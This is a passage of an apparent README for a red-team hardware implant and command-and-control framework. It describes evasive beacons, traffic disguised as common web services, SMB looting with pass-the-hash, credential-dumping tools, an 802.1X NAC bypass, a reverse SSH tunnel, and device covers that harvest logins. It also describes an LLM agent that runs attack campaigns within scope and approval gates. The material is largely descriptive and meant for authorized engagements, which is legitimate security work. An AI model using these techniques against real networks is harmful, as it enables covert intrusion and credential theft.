**Two sockets:** the server listens twice over one application. Beacons call
back to `--host`/`--port` (`0.0.0.0:8443` by default), and that socket answers
nothing but beacon traffic -- the GUI and the `/api/*` routes are not served
there, whatever the path or token. The operator GUI and API are on
`--operator-host`/`--operator-port`, `127.0.0.1:8444` by default, so open
`http://127.0.0.1:8444` on the server itself, or from another machine forward it
over SSH first: `ssh -L 8444:127.0.0.1:8444 <user>@<c2-host>`, then open
`http://localhost:8444`. Setting `--operator-port` equal to `--port` puts both
back on one socket.

**Signing in:** the page is served without the operator token and asks for it
once. The `Token:` line of the startup banner names the file it is kept in,
`operator-token` in the data directory (mode `0600`); the banner never prints
the token itself. The file is rewritten at every start, whether the token was
generated or supplied, and is not removed on exit: delete it if you do not want
a copy left on disk. Once entered, the token is kept in that tab's
`sessionStorage` and sent as an `Authorization` header, never in a
URL, so it stays out of browser history, `Referer` headers and proxy logs.
Closing the tab forgets it; a token the server rejects is forgotten at once and
asked for again.

**GUI Features:**

| Feature | Description |
|---------|-------------|
| Agent Management | List, select, and interact with beacon agents in real-time |
| Interactive Terminal | Send commands to beacons with autocomplete and history |
| File Browser | Navigate the remote filesystem, download files, upload, and loot directories |
| Loot Viewer | Browse and download all collected loot (files, credentials) |
| Process Listing | `tasklist /v` with automatic AV/EDR/SOC product detection (33 products) |
| Netstat View | Parsed network connections table with automatic security assessment |
| Pivot View | Discover and enumerate hosts on adjacent subnets, drawn as a **pivot map** — a visualisation of scan results. It carries no traffic; the thing that does is the reverse SOCKS tunnel, below |
| Tunnel | Start and stop the tunnel server and each endpoint, with the per-identity SOCKS port and its credential ([`docs/TUNNEL.md`](docs/TUNNEL.md)) |
| Operator Shell | One terminal onto the operator's own hardware implant, opened from the header. It runs the endpoint user's own **login shell** where that is bash or zsh, so their prompt and colours apply, and its first line says whether history is off or only not guaranteed off. Not per-agent: lateral movement keeps the task-based `shell`. The channel is raised on an explicit action and dropped when the session ends, and both cost one check-in — the view shows that wait as a number and never shortens the beacon's interval. A window rather than a modal: `_` minimises it to an entry under the agent list and the shell keeps running, `✕` ends it, and a reload restores the card and attaches a **new shell** — the connection *is* the shell, so the previous one is gone ([`docs/TUNNEL.md`](docs/TUNNEL.md)) |
| Server Logs | Global server log viewer with filtering (accessible without active agent) |

#### Transport Protocols

The beacon supports five C2 transport channels, all implemented in pure Python stdlib with zero external dependencies. Multiple protocols can be enabled simultaneously; the beacon tries them in order and falls through to the next on failure.

**Four of the five are independent; DNS is not.** HTTPS, SMB, QUIC and gsocket each carry a registration, a check-in and a result, so a beacon configured with any one of them alone completes a full cycle. DNS carries tasking only: `_beacon_dns` queries a TXT record and decrypts the answer, but there is no `_send_result_dns` and no registration over DNS. A beacon that falls through to DNS alone will execute what it is given and report nothing. Use DNS alongside another channel, not instead of one.

All five transports have a server counterpart. **Four of them have listeners** — separate processes that terminate one protocol each and relay the encrypted payload to the team server's beacon socket. HTTPS is answered two ways: the team server terminates it itself on the socket `--port` names, and an `https` listener exists for when the port a beacon reaches should not be the port the team server binds — on a forwarding host, on 443, holding no key, answering the server's own cover reply to everything that is not a check-in. A listener can be created, started and stopped from the **listener console** in the interface, and one created there comes back serving after a restart. gsocket is answered by a **carrier**: a `gs-netcat` beside the beacon socket that meets the implant's own on the Global Socket Relay Network, so that leg needs no address and no inbound port — at the price of traffic crossing a third party, which belongs in the rules of engagement and not in a config default. **None of them is given the encryption key**, which is what makes one safe to put on an exposed forwarding host. How to configure and run them, including the limits of each and what the relay costs, is [`docs/LISTENERS.md`](docs/LISTENERS.md); the design and the alternatives it rejected are [`docs/superpowers/specs/2026-11-07-c2-listeners-design.md`](docs/superpowers/specs/2026-11-07-c2-listeners-design.md). For what is still open elsewhere in the project, see *Known limits* in [`docs/AGENT.md`](docs/AGENT.md#known-limits), a section held by a test that fails if an entry is fixed and left in the list.

```mermaid
flowchart LR
    B["🦝 Beacon"] --> HTTPS["HTTPS<br/>urllib POST<br/>port 443/8443"]
    HTTPS -->|fail| DNS["DNS<br/>raw socket TXT<br/>port 53"]
    DNS -->|fail| SMB["SMB<br/>named pipe IPC$<br/>port 445"]
    SMB -->|fail| QUIC["QUIC-style<br/>UDP datagrams<br/>port 4433"]
    QUIC -->|fail| GS["gsocket<br/>gs-netcat forward<br/>via the GSRN<br/>(lazy: next cycle)"]
    GS -->|fail| SLEEP["💤 backoff"]

    HTTPS -->|success| OK["✔ tasking"]
    DNS -->|success| OK
    SMB -->|success| OK
    QUIC -->|success| OK
    GS -->|success| OK

    style B fill:#c44,stroke:#333,color:#fff
    style OK fill:#4a9,stroke:#333,color:#fff
    style SLEEP fill:#555,stroke:#333,color:#fff
```

| Protocol | Implementation | Best for |
|----------|---------------|----------|
| **HTTPS** | `urllib` POST with AES-GCM body. Supports Malleable C2 profiles and proxy auto-detection (PAC, env vars). | Default. Blends into normal web traffic. |
| **DNS** | Raw DNS queries via `socket`. Agent ID Base32-encoded into subdomain, tasking via encrypted TXT records. ~200 bytes/query. | Egress-restricted networks. Hard to block. |
| **SMB** | Full SMB2 stack (`socket` + `struct`). Negotiate → anonymous session → IPC$ tree connect → named pipe I/O. Configurable pipe name. | Internal pivoting between beacons. |
| **QUIC** | UDP with QUIC-style framing. AES-GCM encrypted, fragmented into 1200-byte datagrams with stream IDs for reassembly. | Bypassing TCP-only DPI and proxies. |
| **gsocket** | A `gs-netcat` child forwards a local port to a carrier beside the team server, paired by a per-implant secret over the Global Socket Relay Network. The same HTTP client as HTTPS, aimed at that forward on `127.0.0.1`. That forward binds every interface, so the implant's provisioning closes it with a firewall rule. Hardware implant only; started lazily, after the other four have failed. | A network where every address we could name is blocked or burned — at the cost of a third-party relay, and of being recognisable as gsocket. |

#### Malleable C2 Profiles

The team server includes a full Malleable C2 profile system that reshapes beacon traffic to mimic legitimate web services. Profiles control URIs, headers, User-Agent strings, metadata encoding chains, and TLS certificate parameters.

| Capability | Detail |
|------------|--------|
| **8 Built-in Profiles** | Amazon CDN, Slack API, Google APIs, OneDrive Sync, jQuery CDN, GitHub API, Outlook/O365, Cloudflare Workers |
| **Profile Editor** | Syntax highlighting, real-time linting, and a 7-section tutorial sidebar |
| **Burp Suite Import** | Generate profiles from captured HTTP traffic — paste raw request/response and choose encoding |
| **Live Push** | Push a new profile to running beacons without redeployment. Beacon switches URIs, headers, and timing on next check-in. |
| **Verification** | Server captures every beacon HTTP request and confirms profile is actively applied (no Wireshark needed) |

#### Beacon Generator

The GUI-based beacon generator produces fully configured, multi-layer obfuscated payloads:

| Option | Description |
|--------|-------------|
| **Transport Selection** | Enable any combination of HTTPS, DNS, SMB, QUIC with per-protocol configuration. gsocket is not offered: a generated build is one file that spawns no child, so an enabled `gsocket` leg is refused with the reason rather than baked in dead |
| **Encryption** | AES-256-GCM with auto-generated or custom Base64 key |
| **Obfuscation** | 1–6 layers of nested zlib + base64 encoding with randomized variable names |
| **Anti-Analysis** | Sandbox detection (VM artifacts, debugger), process name randomization, jittered sleep |
| **Delivery** | Inline (copy-paste one-liner) or GitHub Gist (private, auto-deletes on first beacon connect) |
| **Profile Injection** | Active Malleable C2 profile is baked into the payload at generation time |
| **Egress Proxy** | Proxy mode (auto / manual / direct) and optional NTLM credentials baked into the payload |

#### Egress Proxy & NTLM Authentication

Enterprise networks rarely allow direct outbound connections. The beacon discovers
and uses the host's proxy automatically, and can authenticate against proxies that
demand NTLM.

| Mode | Behaviour |
|------|-----------|
| `auto` | Discover the proxy from environment variables, the Windows registry, GNOME/KDE settings, macOS `scutil`, or PAC/WPAD. Falls back to a direct connection. |
| `manual` | Always use the configured proxy URL. |
| `none` | Force a direct connection and ignore all environment proxy settings. |

**NTLM proxy authentication:** `urllib` (and WinINet) cannot perform NTLM proxy
auth when the account lives in a different AD domain than the proxy. The beacon
solves this with a loopback CONNECT relay: it listens on `127.0.0.1` on a random
port, performs the full NTLMv2 handshake against the upstream proxy on a single
keep-alive connection, then bridges the raw TCP tunnel.

```mermaid
graph LR
    B["🦝 Beacon<br/>urllib"] -->|"CONNECT via<br/>127.0.0.1:random"| RELAY["NTLM Relay<br/>(in-process)"]
    RELAY -->|"1. CONNECT (no auth)"| PX["Corporate Proxy<br/>(NTLM required)"]
    PX -->|"2. 407 + NTLM offer"| RELAY
    RELAY -->|"3. Type 1 negotiate"| PX
    PX -->|"4. 407 + Type 2 challenge"| RELAY
    RELAY -->|"5. Type 3 authenticate"| PX
    PX -->|"6. 200 Established"| RELAY
    RELAY -->|"raw TCP tunnel"| SRV["C2 Team Server"]

    style B fill:#c44,stroke:#333,color:#fff
    style RELAY fill:#fa0,stroke:#333,color:#000
    style PX fill:#888,stroke:#333,color:#fff
    style SRV fill:#47a,stroke:#333,color:#fff
```

The entire NTLMv2 implementation (including MD4, which `hashlib` does not provide)
is pure stdlib, consistent with the rest of the beacon. Credentials accept
`DOMAIN\user`, `user@domain`, or a separate `domain` field. The workstation name
defaults to the target's real hostname rather than a static string.

```yaml
c2:
  proxy:
    mode: "auto"          # auto | manual | none
    url: ""               # used when mode is manual
    ntlm:
      enabled: true
      host: ""            # empty = reuse the auto-discovered proxy
      port: 8080
      domain: "CORP"      # or inline as "CORP\\alice" in username
      username: "alice"
      password: "s3cret"
      workstation: ""     # empty = target hostname
```

Configurable via `configs/raccoon.yaml` for the implant, or per-payload in the
GUI beacon generator. Use the `proxyinfo` beacon command to confirm which proxy
and identity are in use at runtime.

#### SMBLoot (Pure-Python SMB2 Browser)

Browse, read, and download files from remote SMB shares directly from the beacon, without loading impacket or any other package on the target. The entire SMB2 protocol stack (negotiate, NTLMv2 auth, tree connect, create, read, query directory) is implemented with only `socket`, `struct`, `hashlib`, and `hmac`.

| Action | Command |
|--------|---------|
| List shares | `smbloot <host> <user> <pass> shares` |
| Browse directory | `smbloot <host> <user> <pass> ls <share> [path]` |
| Read file | `smbloot <host> <user> <pass> cat <share> <path>` |
| Download file | `smbloot <host> <user> <pass> get <share> <path>` |
| Recursive tree | `smbloot <host> <user> <pass> tree <share> [path]` |

Pass-the-Hash is supported via LM:NT or bare NT hash format.

**Integrated Offensive Tools:**

| Tool | Purpose | Integration |
|------|---------|-------------|
| [Impacket](https://github.com/fortra/impacket) | PsExec, WMIExec, SMBExec, SecretsDump, Kerberoast, AS-REP Roast, DCSync | GUI menu with credential input |
| [NetExec (nxc)](https://github.com/Pennyw0rth/NetExec) | Host enumeration, AV/EDR detection, credential spraying, custom modules | Pivot view integration + standalone |
| [Lsassy](https://github.com/Hackndo/lsassy) | Remote LSASS credential dumping | Via Impacket menu |
| [RelayKing](https://github.com/depthsecurity/RelayKing-Depth) | NTLM relay vulnerability auditing (SMB/LDAP/HTTP/MSSQL) | Dedicated dialog with domain/target config |
| [Responder](https://github.com/lgandx/Responder) | LLMNR/NBT-NS/mDNS poisoning for credential capture | Interface selection, toggle options |

All five live on the **team-server host**, not on the implant. The shipped
image carries them; `software/c2/start_server.sh` installs them on a host
that runs the server directly. The implant's provisioning
(`software/setup/bootstrap.sh`, `software/setup/build_image.sh`) installs
none of them, and NetExec in particular it cannot: `aardwolf` is a hard
NetExec dependency and publishes no Linux `aarch64` wheel, so installing
it on the device would mean a Rust compiler on the device — measured in a
native aarch64 container, `pip download --only-binary :all: aardwolf` has
no candidate at all. A command the agent writes for `nxc` therefore
belongs on the `server_side` lane; sent to a beacon it answers "command
not found".

**AV/EDR Enumeration:**

The server includes a built-in AV/EDR scanner based on
[NXC's enum_av module](https://github.com/Pennyw0rth/NetExec/blob/main/nxc/modules/enum_av.py)
that remotely detects 35 endpoint protection products via Impacket (DCERPC
LsarLookupNames, IPC$ pipe enumeration, SCM service queries). The beacon also
has a local `avenum` command that checks running services, WMI SecurityCenter2,
firewall rules, AMSI, and AppLocker on the compromised host.

**Encryption:**

All beacon communication uses **AES-256-GCM** authenticated encryption. The
key is always supplied explicitly: the server needs `--key <base64>` and the
beacon needs the same value as `encryption_key`, each exactly 32 bytes once
decoded. There is no default and nothing is derived from the callback URL, so a
server started without a key refuses to run. Make one with
`python3 -c "import os,base64; print(base64.b64encode(os.urandom(32)).decode())"`
(`start_server.sh` can generate one for you). Give it to the server in
`RACCOON_KEY` rather than `--key`, and the operator token in `RACCOON_TOKEN`
rather than `--token`: a command line is visible to every user on the machine
in `ps`, an environment is not. The flags still work, and win over the
variables when both are set. The server uses the
`cryptography` library while the beacon calls OpenSSL via `ctypes`. Both implementations interoperate seamlessly.

#### Quick Start (Native)

```bash
# Linux / macOS
cd software/c2
./start_server.sh

# Windows (PowerShell)
cd software\c2
.\start_server.ps1
```

Both launchers take `RACCOON_KEY` and `RACCOON_TOKEN` from the environment (a
`--key`/`--token` argument wins over its variable) and hand them to the server
in its environment, not its arguments. The operator token is kept in
`~/.raccoon-c2/operator-token` (mode `0600`) and the launcher prints that path.

The launcher checks and installs dependencies automatically (`flask`,
`cryptography`, `impacket`, `ldap3`, `netexec`, `lsassy`), then prompts for
host, port, encryption key, and operator token. The host and port it asks for
are the beacon socket; the GUI is at `http://127.0.0.1:8444`, loopback only
(`--operator-host`/`--operator-port` to change it, an SSH tunnel to reach it
from elsewhere).

#### Quick Start (Docker)

```bash
cd software/c2

# A key is required: the container exits at start without one. Make one with
#   python3 -c "import os,base64; print(base64.b64encode(os.urandom(32)).decode())"
# and give the same value to the beacons' c2.encryption_key.
export RACCOON_KEY=<base64-key>

# Build and run
docker compose up -d

# With custom config
RACCOON_PORT=443 RACCOON_SSL=1 docker compose up -d

# View logs
docker compose logs -f raccoon-c2
```

The Docker image (`python:3.12-slim-bookworm`) includes all tools
pre-installed: Impacket, Lsassy, RelayKing, Responder and NetExec. The
start-up banner lists what is actually present rather than what is intended,
so read it rather than this paragraph. It runs with `network_mode: host` and
`NET_RAW`/`NET_ADMIN` capabilities (required for Responder).

The image's own default user is **not root** — it is `raccoon`, as the
agent image's has always been. The compose service asks for root in one
line (`user: "0:0"`), because Responder needs raw sockets and `cap_add`
adds NET_RAW to the container's bounding set rather than to a non-root
process's effective one. Delete that line and the team server, the GUI,
the API and every Impacket tool still work; Responder and a raw-socket
`nmap -sS` are what stop. The start-up banner says which of the two it
is, so an operator who dropped the line does not learn it from Responder
failing.

The Debian release in that tag is deliberate. The image used to say
`python:3.12-slim`, which moved from Debian 12 to Debian 13 underneath it;
`freerdp2-x11` does not exist in 13, and the build stopped working for
everyone without a commit in this repository.

NetExec used to be the one tool that could be missing, and on arm64 it
always was: its RDP library `aardwolf` publishes no Linux `aarch64` wheel
and builds two Rust extensions from source. The image now builds that one
wheel in a first stage and ships only the wheel, so `nxc` is present on
both architectures and no compiler is in the image an operator runs. Both
architectures are built in CI, because the defect was invisible on x86_64 —
where PyPI does publish a wheel. If the install ever does fail, the build
still succeeds rather than costing every architecture its image, the banner
says the tool is absent, and the CI job for that architecture goes red.

| Environment Variable | Default | Description |
|---------------------|---------|-------------|
| `RACCOON_PORT` | `8443` | Beacon listen port (the agent socket) |
| `RACCOON_HOST` | `0.0.0.0` | Beacon listen address (the agent socket) |
| `RACCOON_OPERATOR_PORT` | `8444` | Operator GUI and API listen port |
| `RACCOON_OPERATOR_HOST` | `127.0.0.1` | Operator GUI and API listen address; loopback, so reach it with `ssh -L 8444:127.0.0.1:8444 <user>@<c2-host>` |
| `RACCOON_KEY` | **required** | AES-256-GCM key (base64, 32 bytes); the container exits without it. Read by the server directly, never put on its command line |
| `RACCOON_TOKEN` | (random) | Operator token for GUI auth, read the same way. Whatever it is, the server keeps it in `operator-token` in `RACCOON_DATA` (mode `0600`) |
| `RACCOON_SSL` | (none) | Enable TLS (set to `1`) |
| `RACCOON_CERT` | (none) | Path to TLS certificate |
| `RACCOON_CERTKEY` | (none) | Path to TLS private key |

#### C2 GUI Demo

<p align="center">
  <img src="docs/screenshots/01_dashboard.png" alt="Raccoon C2 Dashboard" width="800">
</p>

<p align="center"><em>Operator dashboard with live agent sidebar and raccoon wallpaper</em></p>

<details>
<summary><strong>More Screenshots</strong> (click to expand)</summary>
<br>

| Feature | Screenshot |
|---------|------------|
| Interactive Terminal | <img src="docs/screenshots/04_terminal.png" width="400"> |
| File Browser | <img src="docs/screenshots/05_file_browser.png" width="400"> |
| Process Viewer (AV/EDR detection) | <img src="docs/screenshots/06_procs.png" width="400"> |
| Pivot Map (a visualisation of scan results) | <img src="docs/screenshots/09_pivot_map.png" width="400"> |
| Beacon Generator Pipeline | <img src="docs/screenshots/03_pipeline_flow.png" width="400"> |
| Malleable C2 Profile Editor | <img src="docs/screenshots/10_profile_editor.png" width="400"> |
| Profile Library | <img src="docs/screenshots/11_profile_library.png" width="400"> |
| Beacon Config & Persistence | <img src="docs/screenshots/13_beacon_config.png" width="400"> |
| Impacket Tools | <img src="docs/screenshots/15_impacket.png" width="400"> |
| Responder | <img src="docs/screenshots/17_responder.png" width="400"> |
| RelayKing NTLM Relay | <img src="docs/screenshots/18_relayking.png" width="400"> |
| SMBLoot | <img src="docs/screenshots/21_smbloot.png" width="400"> |
| Netstat & Connection Assessment | <img src="docs/screenshots/08_netstat.png" width="400"> |
| Loot Vault | <img src="docs/screenshots/19_loot_vault.png" width="400"> |
| Server Log | <img src="docs/screenshots/20_server_log.png" width="400"> |

</details>

> **Full walkthrough:** [`docs/C2_DEMO.md`](docs/C2_DEMO.md) — 27 sections covering every feature, command reference, Mermaid diagrams, and a full attack flow sequence diagram.

### C2: Automated Attack (autonomous agent)

<p align="center">
  <img src="docs/screenshots/agent_run.gif" alt="An agent campaign, from the form to a refused knock" width="820">
</p>

<p align="center">
  <sub>A campaign that actually ran: the <code>approvals</code> row behind this reads
  <code>exploit_known_poc / refused / operator</code>, and the knock card shows the
  arithmetic that produced it.</sub>
</p>

<p align="center">
  <img src="docs/screenshots/agent_goals.gif" alt="Two goals written before the campaign, quoted to it, and read back with the tasks dispatched for each" width="820">
</p>

<p align="center">
  <sub>And the goals: written <em>before</em> the run exists, quoted to the campaign as
  your statement of what it is for and never as permission, then read back with the
  tasks the orchestrator dispatched for each — kept apart from the rows you cited,
  because one is its account of its own work and the other is your word.
  <code>met</code> is still yours, and no tool can write it.</sub>
</p>


An optional LLM-driven mode **inside** the operator GUI. The agent plans and
runs a campaign against beacons you select, inside a scope you authorise,
while you keep using the terminal beside it. Every action is recorded, and
the ones that could cost the drop-box or the cover come to you as a
question.

<p align="center">
  <img src="docs/screenshots/30_agent_knock_card.png" alt="The agent asking before an exploitation attempt" width="420">
</p>

<p align="center"><em>The agent asks before exploiting: the classifier's reason, the arbiter's arithmetic, and the decision left to the operator</em></p>

| | |
|---|---|
| **Two modes** | *Automated Attack* — you watch and answer each gated action. *Full Automated* — configured, then left alone, with an expected-value check deciding in your place. The gate is in both; only the decider changes. |
| **Never permitted** | Eight irreversible actions are refused in every mode and cannot be approved by anyone: beacon lifecycle, power, networking, firewall, disk, and anything touching the bridge or the cover. |
| **Scope** | Fail-closed. A target that cannot be positively matched to an allowed range is refused — including a range that merely overlaps a denied address. |
| **Phases** | Wire Intel → Orientation → Port/Service Enum → OS/Vuln Fingerprint → Exploitation. The quietest source first; exploitation off by default. |
| **Read it back** | Three views over any campaign in the store, running or finished: the **path** (run → phase → task → model calls), the **findings** (grouped, with their evidence, proof basis and a triage you set, which travels into the report), and the **model** (what it cost, which link of the chain answered, against which budget). Each is a tab beside the stream and a button in the status panel; a finished run can be put back in the pane and stays there. Each attribution says which column carries it, and the four the agent does not record are named rather than guessed from timestamps. |
| **The canvas** | A tab draws the same campaign as a pannable, zoomable graph: fifteen kinds of card, nine edge families, and every edge labelled with the column it rests on. The legend is the filter, the minimap carries a draggable viewport, and the cap is itself a card that says how many rows are not drawn. Inline SVG, no library, no new asset. |
| **One door** | An eye in the toolbar answers four questions in one place: which of the seven views is on the surface, how the windows sit (four arrangements, each a wire preview, remembered), the campaign to put there, and the form that starts one. Thumbnails are drawn from answers already in hand -- a view never opened says so rather than showing an invented picture. The *Automated Attack* button is the switch for the surface: hiding it keeps the run, the viewport and the filter, and pauses the poll. |
| **Goals you set** | A goal is a row *you* write — your sentence, your verdict (`open`, `met`, `missed`, `abandoned`), and citations pointing at findings, tasks, decisions or detections that already exist. Written on their own tab, cited in one click from the finding you are reading or from any citable card on the canvas, carried into the report. The campaign's brief quotes the goals in scope as your statement of what the run is for — it widens nothing: the scope, the risk table and the gate decide exactly as they would with no goal set — and each task records which goal it was dispatched for, so the report can say what the run worked on. Nothing derives a goal's state from the rows and no tool can write it: *met* is your word, and a goal met with nothing cited is shown as exactly that. |
| **Providers** | Anthropic, Amazon Bedrock, OpenRouter, OpenCode Zen, or a local server (Ollama, LM Studio, llama.cpp). No vendor SDK is installed. |
| **Nothing changes without it** | The C2 and the beacon run exactly as they do today with no model configured. A test suite asserts it rather than a sentence promising it. |

```bash
export RACCOON_TOKEN=...          # must be fixed, not the random per-start one
export AGENT_PROVIDER=anthropic
export AGENT_MODEL=claude-sonnet-4-5
export AGENT_API_KEY=...
cd software/c2 && docker compose up --build
```

> **Configuration guide:** [`docs/AGENT.md`](docs/AGENT.md) — providers and
> capability tiers, risk and OpSec profiles with measured numbers, the scope
> rules that surprise people, what the approval gate does and does not
> allow, budgets, what is logged, and a troubleshooting table of the traps
> that actually cost time.

### 802.1X NAC Bypass

The Raccoon Implant can bypass port-based Network Access Control (802.1X) by
sitting inline between an authenticated device and the switch.

```mermaid
graph LR
    SW["Switch<br/>(802.1X enforced)"] -->|"eth0"| PI["Raccoon Implant<br/>br0 bridge"]
    PI -->|"eth1"| DEV["Authenticated<br/>Device"]

    subgraph "Phase 1: EAPOL forwarding"
        direction LR
        DEV -.->|"EAP frames"| PI -.->|"forwarded"| SW
    end

    subgraph "Phase 3: active bypass"
        direction LR
        PI -->|"victim MAC+IP"| SW
    end

    style PI fill:#c44,stroke:#333,color:#fff
    style SW fill:#4a9,stroke:#333,color:#fff
    style DEV fill:#47a,stroke:#333,color:#fff
```

**How it works:**

| Phase | Action | Tools |
|-------|--------|-------|
| 1. EAPOL forwarding | Bridge passes 802.1X auth frames so the victim stays authenticated | `ebtables`, `group_fwd_mask` |
| 2. Discovery | Passive ARP sniffing to learn victim MAC/IP and gateway MAC/IP | `tcpdump` |
| 3. Active bypass | Rewrite implant's outgoing traffic to use victim's MAC+IP | `ebtables`, `iptables`, `arptables` |

The victim's real traffic continues flowing through the bridge untouched.

**Enable in config:**

```yaml
nac_bypass:
  enabled: true
  discovery_timeout: 120
```

**Or run standalone:**

```bash
sudo ./software/setup/nac_bypass.sh setup    # full automated bypass
sudo ./software/setup/nac_bypass.sh status   # show discovered hosts + rules
sudo ./software/setup/nac_bypass.sh reset    # tear down everything
```

### Remote Access (SSH + VNC)

The implant establishes a **reverse SSH tunnel** back to an operator-controlled
server, giving persistent shell access even behind NAT/firewalls. An optional
**VNC server** (headless) provides a graphical desktop, accessible only through
the SSH tunnel.

```mermaid
graph LR
    OP["Operator Machine"] -->|"ssh -p 2222<br/>root@localhost"| SRV["Operator SSH Server<br/>(public IP)"]
    SRV -->|"reverse tunnel<br/>port 2222"| PI["Raccoon Implant<br/>(target network)"]

    PI -.->|"autossh -R 2222:127.0.0.1:22"| SRV

    subgraph "Implant (localhost only)"
        SSHD["sshd :22"]
        VNC["x11vnc :5900"]
    end

    PI --- SSHD
    PI --- VNC

    style OP fill:#47a,stroke:#333,color:#fff
    style SRV fill:#4a9,stroke:#333,color:#fff
    style PI fill:#c44,stroke:#333,color:#fff
```

**Install:**

```bash
sudo ./software/setup/remote_access.sh install     # install + configure
sudo ./software/setup/remote_access.sh show-pubkey  # print key for operator server
sudo ./software/setup/remote_access.sh status       # check services
```

**Access from operator machine:**

```bash
# Shell access (on the operator SSH server):
ssh -p 2222 root@localhost

# VNC access (forward VNC port through the tunnel):
ssh -p 2222 -L 5900:127.0.0.1:5900 root@localhost
# then connect VNC viewer to localhost:5900
```

Both features are independently configurable in `configs/raccoon.yaml`:

```yaml
remote_access:
  ssh:
    ssh_enabled: true
    ssh_remote_host: "c2.example.com"  # operator server
    ssh_remote_user: "raccoon"
    ssh_tunnel_port: 2222              # port on operator server
    ssh_key_type: "ed25519"            # auto-generated keypair
  vnc:
    vnc_enabled: false                 # enable for graphical access
    vnc_port: 5900
    vnc_password: "raccoon"
    vnc_resolution: "1024x768"
```

### Configuration

Edit [`configs/raccoon.yaml`](configs/raccoon.yaml) before deployment. Set
`c2.encryption_key` first: it has no default, and the implant will not start
without a valid one while `c2.fallback.enabled` is on (see *Set `c2.encryption_key`
first* above).

#### Cover Identity

Set `device_mode` at the top of `raccoon.yaml` to choose the device the implant
impersonates. This single flag controls hostname, MAC prefix, and all protocol
emulation. The cover sections below provide the detailed device specs.

```yaml
# Top of raccoon.yaml. This single switch controls the entire setup.
device_mode: "cisco_phone"    # or "hp_printer"
```

| Mode | Value | Best for | Emulated Services |
|------|-------|----------|-------------------|
| Cisco IP Phone 7960 | `cisco_phone` | VoIP/UC environments, conference rooms | HTTP login page, SIP (INVITE/OPTIONS/REGISTER), RTP echo |
| HP LaserJet MFP M478 | `hp_printer` | General offices with network printers | HP EWS login, JetDirect/PJL, LPD, IPP/CUPS, SNMP (BER), Telnet |

Both covers include **credential harvesting** that captures login attempts and forwards them via notifications, **browser fingerprinting** using JavaScript-based recon covering Canvas, WebGL/GPU, WebRTC local IP, screen resolution, timezone, installed plugins, and hardware concurrency, plus **realistic device metadata** with MAC addresses from real vendor OUI ranges and proper protocol responses.

Tune service ports per cover in the same file:

```yaml
  cisco_phone:
    http_port: 80
    sip_port: 5060
    rtp_port: 10000

  hp_printer:
    http_port: 80
    pjl_port: 9100
    lpd_port: 515
    ipp_port: 631
    snmp_port: 161
    telnet_port: 23
```

#### Notifications (Slack / Discord / Teams)

Captured credentials, browser fingerprints, and system events can be pushed to one or more webhook channels in real time.

```yaml
notifications:
  enabled: true
  slack:
    enabled: true
    webhook_url: "https://hooks.slack.com/services/T.../B.../xxx"
  discord:
    enabled: true
    webhook_url: "https://discord.com/api/webhooks/123/abc"
  teams:
    enabled: true
    webhook_url: "https://your-tenant.webhook.office.com/webhookb2/..."
```

**Setting up Microsoft Teams webhooks:**

1. Open Microsoft Teams → select or create a channel for alerts
2. Click the **`...`** menu on the channel → **Connectors** (or **Manage channel** → **Connectors**)
3. Search for **Incoming Webhook** → click **Configure**
4. Give it a name (e.g. "Raccoon Implant") and optionally upload an icon
5. Click **Create** → copy the webhook URL
6. Paste the URL into `notifications.teams.webhook_url` in `raccoon.yaml`

> **Note:** Microsoft is migrating connectors to the Workflows app. If Incoming Webhook is unavailable, create a **Power Automate flow** instead:
> 1. Go to the channel → **`...`** → **Workflows**
> 2. Choose "Post to a channel when a webhook request is received"
> 3. Copy the generated HTTP POST URL
> 4. Use that URL as `webhook_url`. The Raccoon Implant sends Adaptive Cards which both methods support.

All three platforms can be enabled simultaneously. Each credential capture, fingerprint, and health event is dispatched to all enabled channels.

#### Test Server

Test the cover identities locally without deploying to the Pi:

```bash
# Start both covers (non-privileged ports)
python -m software.tests.test_server

# Cisco only
python -m software.tests.test_server --cover cisco

# HP Printer only
python -m software.tests.test_server --cover printer

# With Teams notifications
python -m software.tests.test_server --cover printer \
  --teams-webhook "https://your-tenant.webhook.office.com/webhookb2/..."

# With multiple notification channels
python -m software.tests.test_server --cover both \
  --slack-webhook "https://hooks.slack.com/services/..." \
  --discord-webhook "https://discord.com/api/webhooks/..." \
  --teams-webhook "https://your-tenant.webhook.office.com/..."
```

The test server uses non-privileged ports (8080/8081 for HTTP, 15060 for SIP, etc.) so no root is needed. Endpoints and test commands are printed on startup.

On Windows, set `PYTHONIOENCODING=utf-8` if box-drawing characters fail:

```powershell
$env:PYTHONIOENCODING = "utf-8"
python -m software.tests.test_server --cover both
```

## Project Structure

```mermaid
graph LR
    subgraph hardware
        KICAD["kicad/<br/>Schematic + PCB"]
        GERBER["gerber/<br/>Manufacturing"]
        BOM["bom.csv"]
    end

    subgraph software
        MAIN_PY["main.py"]
        subgraph sniffer
            BTAP["bridge_tap.py"]
            PCAPW["pcap_writer.py"]
        end
        subgraph cover
            CISCO_PY["cisco_phone.py"]
            HP_PY["hp_printer.py"]
        end
        subgraph c2
            SLIVER_PY["sliver.py"]
            BEACON_PY["beacon.py"]
            BEACON_SA["beacon_standalone.py"]
            EXFIL_PY["exfil.py"]
            SERVER_PY["server.py<br/>Team Server + GUI"]
            SMBLOOT_PY["smbloot.py<br/>Pure-Python SMB2"]
            DOCKER["Dockerfile<br/>+ docker-compose.yml"]
        end
        NAC_PY["nac_bypass.py"]
        subgraph setup
            BOOT["bootstrap.sh"]
            BRCFG["configure_bridge.sh"]
            NAC_SH["nac_bypass.sh"]
            REMOTE["remote_access.sh"]
            PERSIST["persist.sh"]
            DEPLOY["deploy_sliver.sh"]
        end
    end

    subgraph services
        SVC_IMP["raccoon-implant.service"]
        SVC_BCN["raccoon-beacon.service"]
        SVC_WD["raccoon-watchdog.service"]
        SVC_SSH["raccoon-ssh-tunnel.service"]
        SVC_VNC["raccoon-vnc.service"]
        INSTALL["install.sh"]
    end

    subgraph configs
        YAML["raccoon.yaml"]
    end
```

## Legal

This tool is intended for use in **authorized red team engagements only**.
Unauthorized use against networks you do not own or have explicit written
permission to test is illegal. The authors assume no liability for misuse.

### Licence

This program is free software; you can redistribute it and/or modify it
under the terms of the **GNU General Public License** as published by the
Free Software Foundation; either **version 2** of the License, or (at your
option) **any later version**. The full text is in
[`LICENSE`](LICENSE), verbatim.

This program is distributed in the hope that it will be useful, but
**without any warranty**; without even the implied warranty of
merchantability or fitness for a particular purpose. See the licence for
details.

**Why version 2 or later, and not something newer.** Of the eight lines in
`software/requirements.txt` — the implant's whole Python surface — exactly
one is copyleft: `scapy`, which is `GPL-2.0-only`, with no "or later"
